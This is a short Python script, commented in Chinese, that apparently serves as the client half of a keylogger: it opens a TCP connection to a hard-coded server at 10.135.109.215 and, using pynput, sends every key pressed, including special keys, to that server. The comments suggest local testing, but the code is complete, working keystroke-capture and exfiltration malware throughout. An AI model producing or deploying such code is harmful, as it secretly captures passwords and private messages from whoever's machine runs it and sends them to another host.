import socket
from pynput import keyboard

# 設定 Server 的 IP (如果在同一台電腦測試請使用 127.0.0.1)
SERVER_IP = '10.135.109.215'
SERVER_PORT = 65432

# 建立 Socket 連線
client_socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
try:
    client_socket.connect((SERVER_IP, SERVER_PORT))
    print("[*] 成功連接到 Server")
except Exception as e:
    print(f"[!] 無法連接到 Server: {e}")
    exit()

def on_press(key):
    try:
        # 一般字元
        k = str(key.char)
    except AttributeError:
        # 特殊按鍵 (如 Ctrl, Alt, Space)
        k = str(key)
    
    try:
        # 發送資料
        client_socket.sendall(k.encode('utf-8'))
    except:
        return False # 停止監聽器

# 開始監聽鍵盤
with keyboard.Listener(on_press=on_press) as listener:
    listener.join()
